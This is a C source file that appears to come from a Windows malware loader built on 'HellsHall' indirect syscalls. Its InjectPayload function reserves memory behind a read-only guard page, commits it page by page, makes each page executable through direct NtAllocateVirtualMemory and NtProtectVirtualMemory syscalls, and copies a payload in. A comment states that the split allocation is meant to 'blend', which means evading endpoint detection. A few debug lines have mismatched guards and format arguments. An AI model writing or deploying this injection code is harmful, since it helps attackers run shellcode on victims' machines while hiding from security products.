#ifdef _DEBUG
#include <stdio.h>
#endif

#include "Include/Helper.h"
#include "Include/Structs.h"
#include "Include/HellsHall.h"

extern NTAPI_FUNC g_Nt; // Defined in main

#define		PAGE_SIZE					4096
#define		SET_TO_MULTIPLE_OF_4096(X)	( ((X) + 4095) & (~4095) )

// allocates multiple times to blend
BOOL  InjectPayload(IN PBYTE pPayload, IN SIZE_T sPayloadSize, OUT PBYTE* pInjectedPayload) {

    if (!g_Nt.isInit)
        return FALSE;

    NTSTATUS	STATUS				=	0x00;
    SIZE_T		sNewPayloadSize		=	SET_TO_MULTIPLE_OF_4096(sPayloadSize),	// rounded up payload size
                sChunkSize			=	PAGE_SIZE;
    DWORD		ii					=	sNewPayloadSize / PAGE_SIZE,			// number of iterations needed
                dwOldPermissions	=	0x00;
    PVOID		pAddress			=	NULL,
                pTmpAddress			=	NULL;
    PBYTE		pTmpPayload			=	NULL;

    // Adding an extra page.
    // This page will remain RO and Reserved
    sNewPayloadSize = sNewPayloadSize + PAGE_SIZE;

    SET_SYSCALL(g_Nt.NtAllocateVirtualMemory);
    STATUS = RunSyscall(NtCurrentProcess(), &pAddress, 0, &sNewPayloadSize, MEM_RESERVE, PAGE_READONLY);
    if (STATUS != 0x00) {
#ifdef _DEBUG
        printf("[!] NtAllocateVirtualMemory[1] Failed With Error: 0x%0.8X\n", STATUS);
#endif
        return FALSE;
    }

    // Fixing up the base address and size to leave a RO page behind
    sNewPayloadSize = sNewPayloadSize - PAGE_SIZE;
    pAddress		= (PVOID)((ULONG_PTR)pAddress + PAGE_SIZE); //one page forward

#ifdef _DEBUG
    printf("\n");
    printf("\t>>> Injecting Payload At: 0x%p \n", pAddress);
    printf("\t>>> Raw Payload Size: %d \n", (int)sNewPayloadSize);
#endif


    // Starting from the base address
    pTmpAddress = pAddress;

    // ALLOCATE - COMMIT + RW
    for (DWORD i = 0; i < ii; i++) {
        SET_SYSCALL(g_Nt.NtAllocateVirtualMemory);
        STATUS = RunSyscall(NtCurrentProcess(), &pTmpAddress, 0, &sChunkSize, MEM_COMMIT, PAGE_READWRITE);
        if (STATUS != 0x00) {
#ifdef DEBUG
            printf("[!] NtAllocateVirtualMemory[2][%d] Failed With Error: 0x%0.8X - %s.%d \n", i, STATUS);
#endif
            return FALSE;
        }
        pTmpAddress = (PVOID)((ULONG_PTR)pTmpAddress + sChunkSize);
    }

    // Starting from the base address
    pTmpAddress = pAddress;

    // RWX
    for (DWORD i = 0; i < ii; i++) {
        SET_SYSCALL(g_Nt.NtProtectVirtualMemory);
        STATUS = RunSyscall(NtCurrentProcess(), &pTmpAddress, &sChunkSize, PAGE_EXECUTE_READWRITE, &dwOldPermissions);
        if (STATUS != 0x00) {
#ifdef DEBUG
            PRINT("[!] NtProtectVirtualMemory[%d] Failed With Error: 0x%0.8X - %s.%d \n", i, STATUS);
#endif
            return FALSE;
        }

        pTmpAddress = (PVOID)((ULONG_PTR)pTmpAddress + sChunkSize);
    }

    // Starting from the base address
    pTmpAddress = pAddress;
    pTmpPayload = pPayload;

    // WRITE
    for (DWORD i = 0; i < ii; i++) {

        MemCopy(pTmpAddress, pTmpPayload, PAGE_SIZE);

        pTmpPayload = (PBYTE)((ULONG_PTR)pTmpPayload + PAGE_SIZE);
        pTmpAddress = (PBYTE)((ULONG_PTR)pTmpAddress + PAGE_SIZE);
    }



    *pInjectedPayload = pAddress;
    return TRUE;
}